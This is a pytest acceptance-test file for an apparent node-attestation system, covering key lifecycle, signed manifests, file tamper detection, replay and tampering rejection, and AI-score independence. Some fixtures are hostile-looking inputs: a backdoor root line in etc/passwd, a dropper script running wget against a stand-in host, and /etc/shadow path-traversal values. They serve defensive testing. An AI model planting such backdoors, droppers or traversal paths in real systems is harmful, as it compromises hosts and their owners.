"""Acceptance tests AT-01..AT-05, AT-07 and scenarios S0-S5, S10 (SRS 11.1, 18)."""

import inspect
import threading
import time

import pytest
from hypothesis import HealthCheck, given, settings
from hypothesis import strategies as st

from aisemes.agent.prover import AgentError, ProverAgent
from aisemes.crypto import CTX_CHALLENGE, CTX_EVIDENCE, SigningKey
from aisemes.manifest import (
    Artefact,
    ManifestBody,
    build_manifest,
    sign_manifest,
    verify_manifest,
)
from aisemes.policy import PolicyOptions, evaluate
from aisemes.protocol import SignedChallenge, SignedEvidence
from aisemes.registry import KeyStatus, RegistryError
from aisemes.verifier import VerifierError

from .conftest import tamper


def resign(agent: ProverAgent, ev: SignedEvidence, **changes) -> SignedEvidence:
    body = ev.body.model_copy(update=changes)
    return SignedEvidence(body=body, signature=agent.key.sign(CTX_EVIDENCE, body.canonical()))


# ------------------------------------------------------------------ AT-01
def test_at01_enrolment_and_key_status(tb):
    k = SigningKey.generate()
    kid = tb.verifier.registry.enrol_node("n-a", k.public_b64, owner="lab")
    assert tb.verifier.registry.key_status(kid, "n-a")[0] == KeyStatus.ACTIVE
    assert tb.verifier.registry.key_status("f" * 32)[0] == KeyStatus.UNKNOWN
    assert tb.verifier.registry.key_status(kid, "someone-else")[0] == KeyStatus.WRONG_OWNER
    with pytest.raises(RegistryError):
        tb.verifier.registry.enrol_node("n-a", SigningKey.generate().public_b64, owner="lab")  # duplicate id
    with pytest.raises(RegistryError):
        tb.verifier.registry.enrol_node("n-b", k.public_b64, owner="lab")  # key reuse
    with pytest.raises(RegistryError):
        tb.verifier.registry.enrol_node("../etc", SigningKey.generate().public_b64, owner="lab")
    tb.verifier.registry.set_key_suspended(kid, True)
    assert tb.verifier.registry.key_status(kid)[0] == KeyStatus.SUSPENDED
    tb.verifier.registry.set_key_suspended(kid, False)
    tb.verifier.registry.revoke_key(kid, reason="test")
    assert tb.verifier.registry.key_status(kid)[0] == KeyStatus.REVOKED


def test_at01_key_expiry(tb):
    k = SigningKey.generate()
    kid = tb.verifier.registry.enrol_node("n-exp", k.public_b64, owner="lab", key_ttl_s=0.01)
    time.sleep(0.05)
    assert tb.verifier.registry.key_status(kid)[0] == KeyStatus.EXPIRED


def test_at01_unknown_and_revoked_key_evidence_rejected(tb, node):
    ag = tb.agents[node]
    ch = tb.verifier.issue_challenge(node)
    ev = ag.answer(ch)
    # evidence signed by an unenrolled key
    rogue = SigningKey.generate()
    body = ev.body.model_copy(update={"key_id": rogue.key_id})
    forged = SignedEvidence(body=body, signature=rogue.sign(CTX_EVIDENCE, body.canonical()))
    r = tb.verifier.submit_evidence(forged)
    assert r.status == "FAIL" and r.reason_codes == ["KEY_UNKNOWN"]
    # the honest evidence still works: the rogue attempt did not consume the nonce
    assert tb.verifier.submit_evidence(ev).status == "PASS"
    tb.verifier.revoke_node_key(node, reason="compromised")
    ev2 = ag.answer(tb.verifier.issue_challenge(node))
    r = tb.verifier.submit_evidence(ev2)
    assert r.status == "FAIL" and r.reason_codes == ["KEY_REVOKED"]


def test_key_rotation(tb, node):
    ag = tb.agents[node]
    newk = SigningKey.generate()
    tb.verifier.registry.rotate_key(node, newk.public_b64)
    r = tb.verifier.submit_evidence(ag.answer(tb.verifier.issue_challenge(node)))
    assert r.status == "FAIL" and r.reason_codes == ["KEY_REVOKED"]
    ag.key = newk
    assert tb.verifier.submit_evidence(ag.answer(tb.verifier.issue_challenge(node))).status == "PASS"


# ------------------------------------------------------------------ AT-02
def test_at02_manifest_signature(tb, alpine, small_services):
    sm = build_manifest("n", alpine, small_services, tb.admin)
    assert verify_manifest(sm, tb.admin_pub) == (True, "OK")
    body = sm.body.model_copy(update={"artefacts": [a.model_copy(update={"expected_hash": "0" * 64})
                                                    for a in sm.body.artefacts]})
    modified = sm.model_copy(update={"body": body})
    assert verify_manifest(modified, tb.admin_pub) == (False, "BAD_MANIFEST_SIGNATURE")
    assert verify_manifest(sm, {"x": tb.admin.public_b64})[1] == "UNTRUSTED_SIGNER"
    assert verify_manifest(sm, tb.admin_pub, node_id="other")[1] == "MANIFEST_WRONG_NODE"
    assert verify_manifest(sm, tb.admin_pub, at=sm.body.expires_at + 10)[1] == "MANIFEST_EXPIRED"
    rev = sign_manifest(sm.body.model_copy(update={"revoked": True}), tb.admin)
    assert verify_manifest(rev, tb.admin_pub)[1] == "MANIFEST_REVOKED"


def test_manifest_rejects_path_traversal_and_duplicates(tb):
    with pytest.raises(ValueError):
        Artefact(artefact_id="a", path="../../etc/shadow", service_id="s", expected_hash="0" * 64)
    with pytest.raises(ValueError):
        Artefact(artefact_id="a", path="/etc/shadow", service_id="s", expected_hash="0" * 64)
    a = Artefact(artefact_id="a", path="x", service_id="s", expected_hash="0" * 64)
    body = ManifestBody(manifest_id="m", node_id="n", version=1, issued_at=0, expires_at=10,
                        signer_key_id=tb.admin.key_id, artefacts=[a, a])
    with pytest.raises(ValueError):
        sign_manifest(body, tb.admin)


def test_agent_refuses_unsigned_or_rollback_manifest(tb, alpine, small_services, node):
    ag = tb.agents[node]
    bad = build_manifest(node, alpine, small_services, SigningKey.generate())
    with pytest.raises(AgentError):
        ag.install_manifest(bad)
    v2 = build_manifest(node, tb.roots[node], small_services, tb.admin, version=2)
    ag.install_manifest(v2)
    with pytest.raises(AgentError, match="rollback"):
        ag.install_manifest(build_manifest(node, tb.roots[node], small_services, tb.admin, version=1))


def test_verifier_manifest_versioning(tb, node, small_services):
    with pytest.raises(VerifierError):
        tb.verifier.store_manifest(build_manifest(node, tb.roots[node], small_services, tb.admin, version=1))
    with pytest.raises(VerifierError):
        tb.verifier.store_manifest(build_manifest(node, tb.roots[node], small_services, SigningKey.generate(), version=5))


# ------------------------------------------------------------------ AT-03
def test_s0_at03_unmodified_passes(tb, node):
    r = tb.attest(node)
    assert r.status == "PASS", r.reason_codes
    assert r.finality == "final"


def test_s1_at03_modified_mandatory_artefact_fails(tb, node):
    assert tb.attest(node).status == "PASS"
    tamper(tb.roots[node] / "etc" / "passwd", b"backdoor:x:0:0::/root:/bin/sh\n")
    r = tb.attest(node)
    assert r.status == "FAIL"
    assert r.reason_codes == ["HASH_MISMATCH:config:etc/passwd"]
    assert r.finality == "final"  # the FAIL transition is recorded by quorum
    for v in tb.validators:
        assert v.ledger.status[node] == "FAIL"


def test_every_rootfs_file_tamper_detected(tb, tmp_path, alpine, services):
    """Detection rate over every mandatory artefact of the real rootfs (RQ1)."""
    tb.add_node("full", alpine, services, tmp_path / "nodes")
    assert tb.attest("full").status == "PASS"
    files = [a.path for a in tb.agents["full"].manifest.body.artefacts]
    root = tb.roots["full"]
    for rel in files:
        orig = (root / rel).read_bytes()
        (root / rel).write_bytes(orig[:-1] + bytes([orig[-1] ^ 1]) if orig else b"x")  # single bit flip
        r = tb.attest("full", finalise=False)
        assert r.status == "FAIL" and any(rel in c for c in r.reason_codes), rel
        (root / rel).write_bytes(orig)
    assert tb.attest("full", finalise=False).status == "PASS"


def test_missing_mandatory_and_optional_drift(tb, tmp_path, alpine):
    svc = {"busybox": ["bin/busybox"], "motd": ["etc/motd"]}
    tb.add_node("n-opt", alpine, svc, tmp_path / "nodes", criticality={"etc/motd": "optional"})
    tamper(tb.roots["n-opt"] / "etc" / "motd")
    r = tb.attest("n-opt")
    assert r.status == "PASS" and r.reason_codes == ["WARN:OPTIONAL_DRIFT:motd:etc/motd"]
    (tb.roots["n-opt"] / "bin" / "busybox").unlink()
    r = tb.attest("n-opt")
    assert r.status == "FAIL" and "MISSING_ARTEFACT:busybox:bin/busybox" in r.reason_codes


def test_s2_unlisted_file_policy(tb, node):
    (tb.roots[node] / "etc" / "dropper.sh").write_text("#!/bin/sh\nwget http://x/y\n")
    assert tb.attest(node).status == "PASS"  # standard depth does not scan
    r = tb.attest(node, depth="deep")
    assert r.status == "PASS" and "WARN:UNLISTED_FILES:1" in r.reason_codes
    tb.verifier.policy_opts.strict_unlisted = True
    for v in tb.validators:
        v.policy_opts.strict_unlisted = True
    r = tb.attest(node, depth="deep")
    assert r.status == "FAIL" and "UNLISTED_FILES:1" in r.reason_codes


def test_lying_agent_inconsistent_lhv_detected(tb, node):
    ag = tb.agents[node]
    ev = ag.answer(tb.verifier.issue_challenge(node))
    lhvs = dict(ev.body.lhvs)
    lhvs["config"] = "0" * 64
    r = tb.verifier.submit_evidence(resign(ag, ev, lhvs=lhvs))
    assert r.status == "FAIL" and "LHV_INCONSISTENT" in r.reason_codes


def test_agent_hiding_measurement_detected(tb, node):
    ag = tb.agents[node]
    ev = ag.answer(tb.verifier.issue_challenge(node))
    r = tb.verifier.submit_evidence(resign(ag, ev, measurements=ev.body.measurements[1:]))
    assert r.status == "FAIL" and any(c.startswith("NOT_MEASURED") for c in r.reason_codes)


# ------------------------------------------------------------------ AT-04
def test_s4_at04_replay_rejected(tb, node):
    ag = tb.agents[node]
    ev = ag.answer(tb.verifier.issue_challenge(node))
    assert tb.verifier.submit_evidence(ev).status == "PASS"
    r = tb.verifier.submit_evidence(ev)
    assert r.status == "FAIL" and r.reason_codes == ["REPLAY"]


def test_at04_expired_challenge(tb, node):
    tb.settings.challenge_ttl_s = 1
    tb.verifier.policy_opts.skew_ms = 0
    ch = tb.verifier.issue_challenge(node)
    ev = tb.agents[node].answer(ch)
    time.sleep(1.2)
    r = tb.verifier.submit_evidence(ev)
    assert r.status == "FAIL" and r.reason_codes == ["STALE"]
    with pytest.raises(AgentError, match="expired"):
        tb.agents[node].answer(ch)


def test_at04_unknown_challenge_and_cross_node(tb, node, tmp_path, alpine, small_services):
    tb.add_node("node-2", alpine, small_services, tmp_path / "nodes")
    ch2 = tb.verifier.issue_challenge("node-2")
    # node-1 cannot answer node-2's challenge
    with pytest.raises(AgentError):
        tb.agents[node].answer(ch2)
    # forge a challenge with the verifier key id but a different nonce: signature check fails at agent
    fake = ch2.body.model_copy(update={"node_id": node, "nonce": "ab" * 32})
    with pytest.raises(AgentError, match="not authenticated"):
        tb.agents[node].answer(SignedChallenge(body=fake, signature=ch2.signature))


def test_s10_unanswered_challenge_inconclusive(tb, node):
    tb.settings.challenge_ttl_s = 1
    tb.settings.clock_skew_s = 0
    tb.verifier.issue_challenge(node)
    time.sleep(1.1)
    out = tb.verifier.expire_challenges()
    assert len(out) == 1 and out[0].status == "INCONCLUSIVE" and out[0].reason_codes == ["NO_RESPONSE"]


def test_s10_missing_or_stale_telemetry_inconclusive(tb, tmp_path, alpine, small_services):
    tb.add_node("quiet", alpine, small_services, tmp_path / "nodes", telemetry_fn=None)
    r = tb.attest("quiet")
    assert r.status == "INCONCLUSIVE" and r.reason_codes == ["TELEMETRY_MISSING"]
    from aisemes.protocol import Telemetry
    tb.agents["quiet"].telemetry_fn = lambda: Telemetry(ts_ms=int(time.time() * 1000) - 10 * 60_000, values={})
    r = tb.attest("quiet")
    assert r.status == "INCONCLUSIVE" and r.reason_codes == ["TELEMETRY_STALE"]


def test_concurrent_double_submission_single_use(tb, node):
    ev = tb.agents[node].answer(tb.verifier.issue_challenge(node))
    results = []
    barrier = threading.Barrier(8)

    def go():
        barrier.wait()
        results.append(tb.verifier.submit_evidence(ev, finalise=False).status)

    ths = [threading.Thread(target=go) for _ in range(8)]
    [t.start() for t in ths]
    [t.join() for t in ths]
    assert results.count("PASS") == 1 and results.count("FAIL") == 7


# ------------------------------------------------------------------ AT-05
TAMPER_FIELDS = {
    "nonce": lambda b: {"challenge": b.challenge.model_copy(update={"nonce": "cd" * 32})},
    "manifest_version": lambda b: {"manifest_version": b.manifest_version + 1},
    "observed_hash": lambda b: {"measurements": [b.measurements[0].model_copy(update={"observed_hash": "e" * 64})]
                                + list(b.measurements[1:])},
    "ghv": lambda b: {"ghv": "f" * 64},
    "node_id": lambda b: {"node_id": "node-x"},
    "measured_at": lambda b: {"measured_at_ms": b.measured_at_ms + 1},
    "telemetry": lambda b: {"telemetry_digest": "a" * 64},
}


@pytest.mark.parametrize("field", list(TAMPER_FIELDS))
def test_s5_at05_in_transit_tampering_rejected(tb, node, field):
    ev = tb.agents[node].answer(tb.verifier.issue_challenge(node))
    body = ev.body.model_copy(update=TAMPER_FIELDS[field](ev.body))
    r = tb.verifier.submit_evidence(SignedEvidence(body=body, signature=ev.signature))
    assert r.status == "FAIL"
    assert r.reason_codes[0] in ("BAD_SIGNATURE", "KEY_WRONG_OWNER", "UNKNOWN_NODE")
    # honest delivery afterwards still succeeds (MITM garbage does not burn the nonce)
    assert tb.verifier.submit_evidence(ev).status == "PASS"


def test_at05_signature_substitution_rejected(tb, node):
    ev = tb.agents[node].answer(tb.verifier.issue_challenge(node))
    other = SigningKey.generate()
    r = tb.verifier.submit_evidence(SignedEvidence(body=ev.body, signature=other.sign(CTX_EVIDENCE, ev.body.canonical())))
    assert r.status == "FAIL" and r.reason_codes == ["BAD_SIGNATURE"]


def test_challenge_substitution_by_valid_signer_detected(tb, node):
    """Agent signs a challenge body that differs from the recorded one."""
    ch = tb.verifier.issue_challenge(node)
    ag = tb.agents[node]
    ev = ag.answer(ch)
    body = ev.body.model_copy(update={"challenge": ch.body.model_copy(update={"expires_at_ms": ch.body.expires_at_ms + 10**7})})
    r = tb.verifier.submit_evidence(SignedEvidence(body=body, signature=ag.key.sign(CTX_EVIDENCE, body.canonical())))
    assert r.status == "FAIL" and r.reason_codes == ["CHALLENGE_MISMATCH"]


# ------------------------------------------------------------------ AT-07
def test_at07_policy_has_no_ai_input():
    params = set(inspect.signature(evaluate).parameters)
    assert not any(p for p in params if "risk" in p or "score" in p or "anomal" in p or "ai" == p)


@given(risk=st.floats(0, 1), tampered=st.booleans())
@settings(max_examples=25, deadline=None, suppress_health_check=[HealthCheck.function_scoped_fixture])
def test_at07_ai_score_cannot_change_verdict(tb, node, risk, tampered):
    from aisemes.db import Node
    root = tb.roots[node]
    p = root / "etc" / "hostname"
    orig = p.read_bytes()
    if tampered:
        p.write_bytes(orig + b"x")
    with tb.db.session() as s:
        s.get(Node, node).risk_score = risk
    r = tb.attest(node, finalise=False)
    p.write_bytes(orig)
    assert r.status == ("FAIL" if tampered else "PASS")
    assert r.risk_score == pytest.approx(risk)  # attached, but not used


def test_evaluate_pure_function_reproducible(tb, node):
    ag = tb.agents[node]
    ch = tb.verifier.issue_challenge(node)
    ev = ag.answer(ch)
    kw = dict(node_public_key=ag.key.public_b64, key_status="active", manifest=ag.manifest, admin_keys=tb.admin_pub,
              recorded_challenge=ch.body, challenge_state="pending", expected_state=(0, "0" * 64),
              now_ms=ev.body.measured_at_ms + 10, opts=PolicyOptions())
    v1, v2 = evaluate(ev, **kw), evaluate(ev, **kw)
    assert (v1.status, v1.reasons, v1.ghv) == (v2.status, v2.reasons, v2.ghv) == ("PASS", [], ev.body.ghv)
